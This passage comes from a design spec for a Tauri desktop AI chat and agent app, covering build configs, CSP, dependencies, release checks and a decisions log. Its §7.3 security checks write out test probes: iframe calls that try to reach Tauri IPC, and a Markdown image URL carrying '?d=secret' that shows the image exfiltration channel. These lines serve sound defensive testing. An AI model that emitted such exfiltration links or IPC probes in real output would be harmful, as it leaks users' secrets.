    "react": "^18.3.1",
    "react-dom": "^18.3.1",
    "react-markdown": "^9.0.1",
    "rehype-highlight": "^7.0.1",
    "rehype-katex": "^7.0.1",
    "remark-gfm": "^4.0.0",
    "remark-math": "^6.0.0",
    "sucrase": "^3.35.0"
  },
  "devDependencies": {
    "@tauri-apps/cli": "~2.12.0",
    "@types/node": "^20.17.0",
    "@types/react": "^18.3.12",
    "@types/react-dom": "^18.3.1",
    "@vitejs/plugin-react": "^4.3.3",
    "fake-indexeddb": "^6.0.0",
    "typescript": "^5.6.3",
    "vite": "^6.0.0",
    "vitest": "^3.0.0"
  }
}
```

New dependency justification (everything else already existed):

| Package | Why | Load |
|---|---|---|
| `@xterm/xterm`, `@xterm/addon-fit` | the only mature terminal emulator for the Terminal pane (W6) | lazy chunk on first terminal |
| `mermaid` | diagrams in replies and artifacts (C8, C9) | lazy chunk on first mermaid block |
| `lowlight` | direct use of highlight.js grammars with per-language lazy loading (perf); already a transitive dependency | entry (core only, no grammars) |
| `sucrase` | JSX/TSX transform for React artifacts (C10, S) | lazy chunk |
| `vitest` (dev) | unit and golden tests | dev only |
| `fake-indexeddb` (dev) | storage tests in Node | dev only |
| `@types/node` (dev) | typing `node:fs` etc. in test files only (`tsconfig.test.json`); app code never sees Node types | dev only |

`@tauri-apps/cli` is pinned to the same minor as `@tauri-apps/api` and the Rust `tauri` crate (2.12) so the CLI's version-mismatch check passes; if P00 must move one, it moves all three together and records it.

`rehype-highlight` and `idb-keyval` stay until P99 removes legacy code (then removed if unused). No state library, no UI kit, no virtualization library, no QR library (QR comes from Rust).

### 6.2 `vite.config.ts` (P00)

```ts
import { defineConfig } from "vite";
import react from "@vitejs/plugin-react";
import { existsSync } from "node:fs";
import { fileURLToPath } from "node:url";

const root = fileURLToPath(new URL(".", import.meta.url));
const input: Record<string, string> = { main: `${root}index.html` };
// the quick-ask window entry exists only after P07 lands
if (existsSync(`${root}src/quick/main.tsx`)) input.quick = `${root}quick.html`;

export default defineConfig({
  plugins: [react()],
  clearScreen: false,
  server: { port: 1420, strictPort: true, watch: { ignored: ["**/src-tauri/**"] } },
  worker: { format: "es" },
  build: {
    target: "chrome120",
    cssCodeSplit: true,
    manifest: true,
    modulePreload: { polyfill: false },
    rollupOptions: {
      input,
      output: { manualChunks: { react: ["react", "react-dom", "react/jsx-runtime"] } },
    },
  },
});
```

`vitest.config.ts` (P00):
```ts
import { defineConfig } from "vitest/config";
export default defineConfig({
  test: { environment: "node", include: ["src/**/*.test.ts", "src/**/*.test.tsx"], passWithNoTests: true },
});
```
Tests run in Node ≥ 20 (`crypto.subtle`, `CompressionStream`, `structuredClone`, `MessageChannel` are built in). Tests that need a DOM set `// @vitest-environment jsdom` only if `jsdom` exists; otherwise they test pure helpers (P02/P09/P10 split DOM-free logic for this reason). Fixtures are imported with `?raw` (`import sse from "../__fixtures__/openai-chat/tools.sse?raw"`), which Vitest supports and `vite/client` types.

`quick.html` (P00):
```html
<!doctype html>
<html lang="en">
  <head><meta charset="UTF-8" /><meta name="viewport" content="width=device-width, initial-scale=1.0" /><title>Quick ask</title></head>
  <body><div id="root"></div><script type="module" src="/src/quick/main.tsx"></script></body>
</html>
```

### 6.3 `tsconfig.json` (P00)

```json
{
  "compilerOptions": {
    "target": "ES2022",
    "useDefineForClassFields": true,
    "lib": ["ES2022", "DOM", "DOM.Iterable"],
    "types": ["vite/client"],
    "module": "ESNext",
    "skipLibCheck": true,
    "moduleResolution": "bundler",
    "allowImportingTsExtensions": true,
    "resolveJsonModule": true,
    "isolatedModules": true,
    "noEmit": true,
    "jsx": "react-jsx",
    "strict": true,
    "noUnusedLocals": true,
    "noUnusedParameters": true,
    "noFallthroughCasesInSwitch": true
  },
  "include": ["src"],
  "exclude": ["src/**/*.test.ts", "src/**/*.test.tsx", "src/**/__tests__/**", "src/**/__fixtures__/**"]
}
```

`tsconfig.test.json` (P00) — typechecks tests only; `npm run build` never compiles them:
```json
{
  "extends": "./tsconfig.json",
  "compilerOptions": { "types": ["vite/client", "node"], "noUnusedLocals": false },
  "include": ["src/**/*.test.ts", "src/**/*.test.tsx", "src/**/__tests__/**/*.ts", "src/**/__tests__/**/*.tsx"],
  "exclude": []
}
```
Workers: `search.worker.ts` is imported with `new Worker(new URL("./search.worker.ts", import.meta.url), { type: "module" })`; inside, type `self` locally (`const ctx = self as unknown as { onmessage: ((e: MessageEvent) => void) | null; postMessage(m: unknown): void }`) instead of adding the WebWorker lib.

### 6.4 `src-tauri/tauri.conf.json` and capabilities (P99)

```json
{
  "$schema": "https://schema.tauri.app/config/2",
  "productName": "RouterChat",
  "version": "1.0.0",
  "identifier": "dev.routerchat.desktop",
  "build": {
    "beforeDevCommand": "npm run dev",
    "devUrl": "http://localhost:1420",
    "beforeBuildCommand": "npm run build",
    "frontendDist": "../dist"
  },
  "app": {
    "windows": [
      {
        "label": "main",
        "title": "RouterChat",
        "width": 1440,
        "height": 920,
        "minWidth": 960,
        "minHeight": 600,
        "decorations": false,
        "dragDropEnabled": false,
        "backgroundColor": "#161616"
      }
    ],
    "security": {
      "csp": "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self' data:; connect-src 'self' ipc: http://ipc.localhost data: blob:; frame-src http://rcart.localhost rcart:; worker-src 'self' blob:; media-src 'self' data: blob:; object-src 'none'; base-uri 'none'; form-action 'none'",
      "devCsp": "default-src 'self' http://localhost:1420; script-src 'self' 'unsafe-inline' http://localhost:1420; style-src 'self' 'unsafe-inline' http://localhost:1420; img-src 'self' data: blob: http://localhost:1420; font-src 'self' data: http://localhost:1420; connect-src 'self' ipc: http://ipc.localhost data: blob: http://localhost:1420 ws://localhost:1420; frame-src http://rcart.localhost rcart:; worker-src 'self' blob: http://localhost:1420; media-src 'self' data: blob:; object-src 'none'; base-uri 'none'; form-action 'none'"
    }
  },
  "bundle": {
    "active": true,
    "targets": ["nsis", "msi"],
    "icon": ["icons/32x32.png", "icons/128x128.png", "icons/128x128@2x.png", "icons/icon.icns", "icons/icon.ico"]
  },
  "plugins": {
    "updater": {
      "pubkey": "REPLACE_WITH_UPDATER_PUBLIC_KEY",
      "endpoints": ["https://github.com/REPLACE_OWNER/RouterChat/releases/latest/download/latest.json"],
      "windows": { "installMode": "passive" }
    }
  }
}
```
**Never change** `identifier` or `useHttpsScheme` (IndexedDB origin `http://tauri.localhost` must stay stable). `createUpdaterArtifacts` stays off until release keys exist (docs/RELEASING.md).

`build.rs` declares the app manifest (§3.10 Command ACL): `tauri_build::try_build(tauri_build::Attributes::new().app_manifest(tauri_build::AppManifest::new().commands(&[/* every command name in §3.8 */])))`. `permissions/app-main.toml` defines `[[set]] identifier = "app-main"` listing `allow-<command-name>` for all of them (Tauri generates those permission ids from the manifest).

`capabilities/default.json` (windows `["main"]`): `app-main`, `core:default`, `opener:default`, `opener:allow-open-path` (`**`), `opener:allow-reveal-item-in-dir` (`**`), `opener:allow-open-url`, `dialog:default`, `core:window:allow-minimize`, `core:window:allow-unminimize`, `core:window:allow-toggle-maximize`, `core:window:allow-internal-toggle-maximize`, `core:window:allow-is-maximized`, `core:window:allow-is-minimized`, `core:window:allow-start-dragging`, `core:window:allow-close`, `core:window:allow-destroy`, `core:window:allow-hide`, `core:window:allow-show`, `core:window:allow-set-focus`.
`capabilities/quick.json` (windows `["quick"]`): `core:event:default`, `core:window:allow-hide`, `core:window:allow-start-dragging`, `core:window:allow-set-focus`. No app commands (the quick window talks to main only through `quick:*` events).
All Tauri plugins added in v1 (notification, global-shortcut, updater, process, autostart, window-state, single-instance) are driven from Rust, so no JS plugin permissions are needed. `dialog` is also used from Rust (`secret_rebind` confirm); its JS permissions stay on `main` only.

### 6.5 `src-tauri/Cargo.toml` (P00)

```toml
[package]
name = "routerchat"
version = "1.0.0"
description = "Desktop chat and agent app for OpenRouter and other model providers"
edition = "2021"
rust-version = "1.92"
resolver = "3"

[lib]
name = "routerchat_lib"
crate-type = ["staticlib", "cdylib", "rlib"]

[build-dependencies]
tauri-build = { version = "2", features = [] }   # keep the version already in Cargo.lock (matches tauri 2.12)

[dependencies]
# tauri stays on 2.12.x to match @tauri-apps/api ~2.12 and @tauri-apps/cli ~2.12 (CLI rejects mismatched minors)
tauri = { version = "~2.12", features = ["tray-icon", "image-png"] }
tauri-plugin-opener = "~2.7"      # 2.7.3 in the current lock
tauri-plugin-dialog = "~2.6"      # 2.6.0 in the current lock; JS @tauri-apps/plugin-dialog ~2.6
# New plugins: P00 replaces each "2" below with "~<major.minor>" of the newest release whose tauri requirement is
# satisfied by 2.12.x and that builds on rustc 1.92 (added one by one with `cargo add`, never a blanket `cargo update`).
tauri-plugin-notification = "2"
tauri-plugin-window-state = "2"
tauri-plugin-updater = "2"
tauri-plugin-process = "2"
tauri-plugin-autostart = "2"
serde = { version = "1", features = ["derive"] }
serde_json = "1"
tokio = { version = "1", features = ["process", "time", "io-util", "rt", "macros", "sync", "net", "fs"] }
ignore = "0.4"
globset = "0.4"
regex = "1"
dunce = "1"
base64 = "0.22"
pdf-extract = "0.7"
calamine = "0.26"
zip = { version = "2", default-features = false, features = ["deflate"] }
reqwest = { version = "0.12", default-features = false, features = ["native-tls", "native-tls-alpn", "gzip", "brotli", "http2"] }
png = "0.18"
jpeg-encoder = "0.6"
portable-pty = "0.9"
axum = { version = "0.8.9", default-features = false, features = ["http1", "json", "query", "tokio", "ws"] }
qrcode = { version = "0.15", default-features = false, features = ["std", "svg"] }
if-addrs = "0.15"
getrandom = "0.3"
sha2 = "0.10"
subtle = "2.6"
futures-util = { version = "0.3", default-features = false, features = ["sink", "std"] }

[target.'cfg(not(any(target_os = "android", target_os = "ios")))'.dependencies]
tauri-plugin-single-instance = "2"   # pinned by P00 like the plugins above
tauri-plugin-global-shortcut = "2"   # pinned by P00 like the plugins above

[target.'cfg(windows)'.dependencies]
windows-sys = { version = "0.61", features = [
  "Win32_Foundation", "Win32_Graphics_Gdi", "Win32_UI_WindowsAndMessaging", "Win32_UI_Input_KeyboardAndMouse",
  "Win32_UI_HiDpi", "Win32_System_Power", "Win32_System_JobObjects", "Win32_System_Threading", "Win32_Security",
] }
keyring = { version = "=3.6.3", features = ["windows-native"] }

[dev-dependencies]
tokio = { version = "1", features = ["rt-multi-thread", "macros"] }
tokio-tungstenite = "0.29"
tempfile = "3"

[profile.release]
codegen-units = 1
lto = true
opt-level = "s"
panic = "unwind"
strip = true

[profile.release.package.png]
opt-level = 3
[profile.release.package.fdeflate]
opt-level = 3
[profile.release.package.jpeg-encoder]
opt-level = 3
[profile.release.package.regex-automata]
opt-level = 3
[profile.release.package.lopdf]
opt-level = 3
[profile.release.package.pdf-extract]
opt-level = 3
[profile.release.package.ignore]
opt-level = 3
[profile.release.package.routerchat]
opt-level = 3
```
P00 verifies with `cargo check --all-targets` on the installed stable 1.92.0 toolchain (no `+1.92`, no `rust-toolchain.toml`, see §0.2 and §9); with `rust-version` + `resolver = "3"` Cargo prefers dependency versions compatible with 1.92. Any manual pin is recorded in the hand-off. `keyring` 4.x must not be used. `native-tls-alpn` is required for reqwest to negotiate HTTP/2 over native-tls.

---

## 7. Global testing and release checklist (P99 runs; owners fix)

### 7.1 Automated
- `npm run typecheck` (app + test configs, 0 errors), `npx vitest run` (all packages), `cargo test --manifest-path src-tauri/Cargo.toml --all-targets`, `cargo check --manifest-path src-tauri/Cargo.toml --all-targets`, `npm run build`, `npm run check:bundle`, `npm run tauri build -- --debug`.

### 7.2 v0.3 parity (must all still work)
Every parameter in the old panel can be set and is sent (request preview) · OpenRouter models, providers and endpoints load; endpoint pin/prefer/ignore works · streaming with reasoning, images, citations, logprobs · regenerate / edit / branch / delete · raw view: full request/response for recent messages, summary (url, model, params, response metadata) for older ones · unlabelled code fences are still highlighted (auto-detect) · role insert / prefill / generate from history (Developer mode, on for migrated profiles) · attachments (image, PDF, audio, text) by picker, paste and drop · all 16 agent tools in a workspace incl. PDF paging (`pages`), Word/Excel/PowerPoint extraction, background commands, `fetch_url` · approvals in all modes, always-allow, undo for write/edit/delete/move · AGENTS.md loading, `/init`, `/review`, `/summarize`, `/compact`, `/clear`, `/new`, `/mode`, `/cost`, `/help`, `/model`, `/params`, `/folder`, `/mcp`, `/computer` · MCP stdio and HTTP: connect, tools, logs, reconnect, auto-approve policies, images in results · computer use: screenshot, click, type, scroll, zoom, failsafe corner, minimize while working · @mentions attach files · export/import JSON and Markdown · web search default carried over from v0.3 settings and presets · `Start-Process`/`start` from an agent command still leaves the launched app running · v0.3 data migrated intact (incl. a profile with duplicate message ids across two chats).

### 7.3 New behaviour
Chat/Workspace switch opens that mode's last conversation, with needs-you badges; Ctrl+N (reuses an empty chat) / Ctrl+Shift+N / Ctrl+O rules · MCP no longer enables tools in plain chats; a chat with a still-connecting connector waits instead of silently dropping tools · versions pager after regenerate and edit; inline user-message edit · palette sections and prefixes (`@` files, `m:` models, `tag:`) · Esc rule (blur first, double-Esc stop) · Shift+Tab never reaches Full access · approval shortcuts don't fire while typing · queue while running and Ctrl+Enter interrupt · Ctrl+F find in a 1,000-message chat · attention bar items incl. shared folder and folder missing · Agents sheet · needs-you pill on the Settings page · Library page · notifications and taskbar overlay when unfocused; focus-follows-notification · tray (remote label in sync), close-to-tray with a turn still streaming while hidden, quit with close-to-tray off ends the process · quick ask (opt-in hotkey) streams while main is hidden · update banner and restart flushes data · settings search · onboarding on a fresh profile, and offline with only Ollama · projects with knowledge, assistants, prompt templates · artifacts sandboxed and auto-opened · Mermaid · code-block apply with diff preview · Changes pane with git, discard + restore, rewind · post-turn "N files changed" footer · Terminal · plan mode end to end · direct providers: OpenAI, Anthropic (thinking + tools), Groq, DeepSeek (thinking + tools), Ollama auto-detected, custom endpoint · key in Credential Manager, not in localStorage (inspect WebView2 profile) · usage dashboard and budget block · error rows for 402, rate limit countdown, offline, local server down, interrupted reply after a forced quit · bootstrap recovery screen (simulate a blocked DB) · remote control checklist (remote-control.md §12.4) incl. new-IP re-confirmation and escalation clamps · light/dark/system themes, accents (contrast), compact density, reduced motion · keyboard-only use of every pane · a thrown error in one pane shows only that pane's fallback.

**Security checks (P99, scripted where possible):** from inside an artifact iframe, `window.__TAURI_INTERNALS__?.invoke("app_info")`, `fetch("http://ipc.localhost/app_info")` and `window.chrome?.webview?.postMessage(...)` all fail or are absent (else switch to the child-webview fallback, §2.9) · from the quick window, `invoke("write_file", …)` is rejected by the ACL · a Markdown reply containing `![x](https://example.com/p.png?d=secret)` makes no network request until "Load" is clicked (check the WebView2 network log) · `fetch(dataUrl)` works in the production build (CSP `connect-src data: blob:`) · `secret_rebind` to a new origin shows the native dialog and Cancel leaves the key in place · `location.origin === "http://tauri.localhost"`.

### 7.4 Performance (with `/perf-seed 1000` fixtures; record numbers)
§3.11 targets. Use the dev HUD and the CDP procedure in performance.md §10.2.

---

## 8. Risks and decisions log

| # | Decision / risk | Rationale / mitigation |
|---|---|---|
| D1 | Hand-rolled store, no zustand | Task constraint (no heavy deps); ~60 lines with `useSyncExternalStore` covers selectors. |
| D2 | IndexedDB v2 in the webview, not SQLite in Rust | Remote relays through the webview anyway; avoids a Rust DB layer and a second migration path in this pass; `ChatRepo` boundary keeps SQLite possible later. FTS via worker scan meets targets for typical sizes. |
| D3 | Full message load per opened conversation (no paging) | Rows are small once blobs/debug move out; simplifies the tree; LRU of 5 open chats bounds memory. Revisit if chats exceed ~5k messages. |
| D4 | Message tree with `parentId` + `currentLeafId` | Needed for versions, compare and rewind; migration converts linear chats. |
| D5 | Engine stays in TypeScript | Reuses the v0.3 harness; remote/quick/scheduler use `EngineApi`; Rust handles only I/O. |
| D6 | All model HTTP via Rust `net_stream` | CORS-free, keys never in JS, allows locking `connect-src`. Risk: Channel ordering → settle on terminal event. |
| D7 | Custom title bar (`decorations: false`) | Saves ~90 px and enables the breadcrumb. Risk: no Windows 11 Snap Layouts flyout on the maximize button (Win+Z and Win+arrows still work). Accepted for v1; `tauri-plugin-decorum` is a v1.1 candidate. |
| D8 | Artifacts on a custom `rcart` origin | `srcdoc`/`blob:` frames inherit the app CSP; a separate origin with its own CSP isolates scripts and blocks exfiltration. |
| D9 | Rust modules wired only by P99; harness tests meanwhile | Lets four Rust packages build in parallel without editing `lib.rs`. Constraint: no `crate::` paths in new modules. |
| D10 | Updater shipped with placeholder config | Release signing keys belong to the user; the feature reports "not configured" until keys and endpoints are set (docs/RELEASING.md). |
| D11 | `dragDropEnabled: false` kept (HTML5 drag-drop) | Gives `File` objects for attachments with no Rust round trip and keeps the composer drop overlay simple. Cost: no file paths, so "drop a folder to open it as a workspace" is not possible and very large files are read into JS memory (attachments are capped anyway). Native drag-drop with paths routed through Rust is Later. |
| D12 | Context breakdown merged into Info (no Context pane) | Info, Context and the usage popover overlapped; one place for numbers, fewer inspector tabs in Workspace mode. |
| D13 | Library page instead of Settings sections for assistants/prompts/memory | ChatGPT/Claude users look for these in the sidebar, not Settings; Settings keeps only defaults. |
| D14 | Quick-ask hotkey off by default | Alt+Space is the Windows window menu and PowerToys Run; any global default steals a chord from every app. Offered in onboarding and What's new. |
| D15 | Stable per-pane shortcuts `Alt+1…7`, inspector toggle `Ctrl+Shift+B` | Numbered Ctrl+Alt shortcuts shifted with the mode and collide with AltGr layouts. |
| D16 | Remote images click-to-load | Closes the Markdown image exfiltration channel; costs one click per remote image. |
| R1 | WebView2 throttling while minimized/hidden (remote, quick ask, tray) | No timers on streaming paths; streamStore flushes via MessageChannel when hidden (§3.2); Web Lock while remote is on, keep-awake, close-to-tray; manual test: quick ask streams while main is in the tray. |
| R2 | Parameter acceptance drift across providers | Drop-don't-fail with "Not sent" chips; single retry without the named param on 400. |
| R3 | Mermaid under a strict CSP | `script-src` is never relaxed; fallback is rendering Mermaid in the `rcart` sandbox. |
| R4 | Integration of 17 packages | Frozen contracts, slots/registries instead of cross-imports, hand-off notes, P99 owns wiring. |
| R5 | `portable-pty`/`keyring`/plugins on Rust 1.92 and Tauri 2.12 | P00 validates the whole graph with `cargo check --all-targets` before others build; plugins added one by one against tauri 2.12; pins recorded. |
| R6 | Plaintext MCP secrets in settings | Unchanged from v0.3; documented in the Connectors help; redacted in exports; never sent to remote clients. Moving them to Credential Manager is v1.1. |
| R7 | Artifact frames might still reach Tauri IPC in WebView2 | Verified by the §7.3 security checks; fallback is a separate child webview without capabilities. |
| R8 | Entry bundle budget (350 KB / 110 KB gzip) | Mandatory lazy list (§0.1 rule 12), per-package size reports, P00 baseline; first fallback is lazy `react-markdown` (§3.11). |

**Deferred items (Later) and why** — owners must not re-scope these silently:

| Item | Source | Why deferred |
|---|---|---|
| Multi-model compare (C11) | feature-gap | Needs a column layout, per-column streaming and tree semantics for "continue with this"; no owner had capacity; `compareGroup` stays reserved. |
| Scheduled tasks / automations | feature-gap (SHOULD) | Needs the app (or a Task Scheduler entry) running while closed, plus a headless engine path; v1 keeps the engine in the webview (D5). |
| `tauri-plugin-deep-link` | feature-gap | Only useful with notification click-through or sharing links; neither ships in v1 (focus-follows-notification covers the common case). |
| Telegram remote | remote-control.md | Third-party relay and bot token management; LAN + Tailscale/Cloudflare covers remote in v1. |
| Prompts as files in `%APPDATA%`, SKILL.md compatibility | feature-gap | IndexedDB library first; file sync needs a watcher and conflict rules. User slash commands from folders (W10, S) cover the file-based workflow partially. |
| Message-search filters (role, model, project, date) | ux-audit | Worker search ships first; `searchMessages` already accepts `role`/`convIds` so filters are a UI addition later. |
| Project zip export | feature-gap | Full v2 backup covers data safety; per-project packaging is a nice-to-have. |
| Binary IPC for screenshots (performance P1-3) | performance.md | JPEG q80 already cuts payloads ~5×; raw `InvokeBody` adds complexity across P05/P08 for a small gain. |
| Per-chat image gallery (C14 part) | feature-gap | Images render inline; a gallery view is polish. |
| Native file/folder drag-drop with paths | feature-gap | See D11. |

---

## 9. Open questions and review decisions (revision 2)

Three reviews (ownership/contracts, UX/IA, completeness/security) were applied to this spec. Accepted findings are folded into the sections above; the frozen contracts (§4.1, §4.3, §4.4) were changed **before** P00 writes them, so P00 still writes them verbatim. This section records what was rejected or changed from the reviewer's proposal, and why.

### 9.1 Decisions that differ from a reviewer's proposal

| Finding | Decision | Reason |
|---|---|---|
| Add `rust-toolchain.toml` with `channel = "1.92.0"` (completeness #1) | **Not added.** All commands use plain `cargo`; P00 records `rustc -V`. | The only installed toolchain is named `stable` (= 1.92.0). A `1.92.0` channel file makes rustup download a second, separately-named toolchain (fails offline, doubles the target cache) — the same problem as `cargo +1.92`. `rust-version = "1.92"` + resolver 3 already keep resolution MSRV-aware. |
| Share `net::client()` with `procs::fetch_url` and `mcp.rs` (ownership #13) | **Dropped for v1**; each keeps its own client. | The sharing has no functional benefit large enough to justify a P99-time cross-module edit; recorded in §3.7. |
| Generic `<R: Runtime>` P99-facing signatures (ownership #34) | Exact signatures given on the default `tauri::Wry` runtime (§3.7). | Generic signatures would force the remote bridge and desktop state to be generic too; harness tests exercise pure helpers instead. |
| Sync-command rule vs remote-control.md §4.3 (ownership #35) | **§3.7 wins**: device-file/QR/restart commands become `async`. | Same names, args and results; JS already awaits every `invoke`. |
| Overlay hosts (ownership #24) | `PromptFillHost` and `PairDialogHost` removed; `{kind:"custom"}` kept, backed by a new `registerOverlay` registry (§4.6.7). | Keeps one generic extension point instead of per-package hosts. |
| Ctrl+Backspace denies approvals (ownership #17, UX #12) | Deny is **Ctrl+Shift+Backspace**, and both approval shortcuts follow a focus rule (only with an empty composer or focus outside text fields). | Fixes both the delete-word clash and accidental Ctrl+Enter approvals. |
| Agents "view" (UX #3) | Implemented as an **Agents sheet** (right sheet, Ctrl+Shift+A), not a third sidebar mode. | Keeps the two-mode model the user asked for while giving the Antigravity-style manager. |
| Esc stops only when the composer is empty (UX #11) | Accepted with a refinement: with text, Esc blurs; with an empty composer, **double Esc** (within 1 s) stops, with an on-screen hint. | A single stray Esc never kills a long agent run. |
| Stable pane shortcuts as `Ctrl+Alt+F/C/P/T` (UX #23) | **`Alt+1…Alt+7`** per pane id, and the inspector toggle moved to `Ctrl+Shift+B`. | Ctrl+Alt+letter is AltGr+letter on many layouts (e.g. Polish AltGr+A = ą), which UX #24 itself flags. |
| Palette model prefix (UX #32) | `@` = files everywhere; models use **`m:`**; prefixes shown as clickable chips. | As proposed; `m:` chosen over `model:` for speed. |
| Incognito shortcut Ctrl+Shift+I (UX #31) | No default shortcut; New ▾ menu and palette only. | Ctrl+Shift+I opens WebView2 devtools in dev builds. |
| Multi-model compare (UX #31, completeness #35) | **Moved to Later**; `EngineApi.compare()` removed from the frozen contract; `compareGroup` reserved. | No owner in this pass; better than a frozen API nobody implements. |
| Image mode (UX #31, completeness #35) | Kept as S, assigned to P11 (toggle + aspect/size) and P10 (inline render, lightbox, Save); gallery Later. | Small, clear owners. |
| Tags (UX #30) | Kept **M** with a minimal UI (⋯ ▸ Tags…, chips, sidebar filter, palette `tag:`). | Already a v0.3-era expectation; the UI is small. |
| Status shapes (UX #40) | Needs-you uses **◆** (not ⛨), unread ●, running ◐, error !. | ⛨ already means "approval/permission" on tool rows and the permission chip; reusing it for a sidebar state would be ambiguous. |
| Accent contrast (UX #40) | Added `--accent-solid` (darker, ≥ 4.5:1 with white) for filled surfaces + `--on-accent`; light theme uses the solid value for accent text. | Keeps the bright accents for rules/rings in dark mode. |
| Remote session hijack on LAN (completeness #11) | **Re-confirm on IP change** + default idle expiry **7 days**; the "view + approve" middle scope was not added. | A sniffed cookie replayed from another LAN host changes the source IP, which triggers desktop confirmation; a new scope would change the protocol and phone UI late. Skipped when `behindProxy` (the proxy's identity layer protects that path). |
| Notification click opens the chat (completeness #16) | **Focus-follows-notification** (60 s window) instead of launch args via single-instance. | `tauri-plugin-notification` toasts on Windows don't relaunch the app with arguments; deep links are Later. |
| Artifact IPC isolation (completeness #5) | Mandatory runtime test (§7.3) + fallback to a capability-less child webview; no Rust-side origin filter. | Tauri's invoke handler doesn't reliably expose the calling frame's origin; the test decides empirically on WebView2. |
| Incognito writes nothing (completeness #29) | Blobs memory-only, no debug, no memory tools — but **usage rows are still recorded**. | Usage rows hold no content or conversation link, and budgets must count all spend. |
| Developer mode for migrated users who used the features (completeness #33) | Turned on for **all** migrated profiles. | v0.3 data doesn't reliably record whether role insert/prefill was used. |
| `dragDropEnabled` (completeness #34) | Kept `false`; logged as D11 with the folder-drop feature in Later. | Native drop changes attachment ingestion (paths → Rust reads) late in the pass. |
| Bundle budget (ownership #32) | Gate kept; P00 baseline, per-package reports, mandatory lazy list, named first fallback (lazy `react-markdown`). | A measurable gate with a plan beats loosening it up front. |
| Mermaid rendered inline under the app CSP (completeness #6) | Mermaid stays inline with `securityLevel:"strict"`; sandbox rendering is the fallback, and `script-src` is never relaxed. | Inline keeps diagrams fast; strict mode disables click handlers and HTML labels. |

### 9.2 Open questions (owners resolve and record in their hand-off)

1. **Tauri plugin versions for tauri 2.12** (P00): exact `~` pins for notification, window-state, updater, process, autostart, single-instance, global-shortcut that accept tauri 2.12.x and build on 1.92.
2. **WebView2 artifact isolation** (P99): result of the §7.3 IPC test; if it fails, the child-webview fallback and its cost.
3. **Entry bundle** (P00 → P99): baseline and final numbers; whether the lazy `react-markdown` fallback was needed.
4. **Mermaid under the app CSP** (P10): inline vs sandbox outcome.
5. **providers.md open items** (P17): Anthropic structured-output field, Gemini thought-signature field, Grok `reasoning_effort`.
6. **Native confirm from `secret_rebind`** (P04): whether the blocking `tauri_plugin_dialog` call inside `spawn_blocking` behaves on Windows when the main window is hidden (fallback: show main first).
7. **IP re-confirmation UX on mobile networks** (P06/P16): phones that hop between Wi-Fi access points on the same LAN may change IP more often than expected; if it's noisy in the §12.4 manual test, P16 adds "Trust this device on any address" per device (writes a device flag; no protocol change).
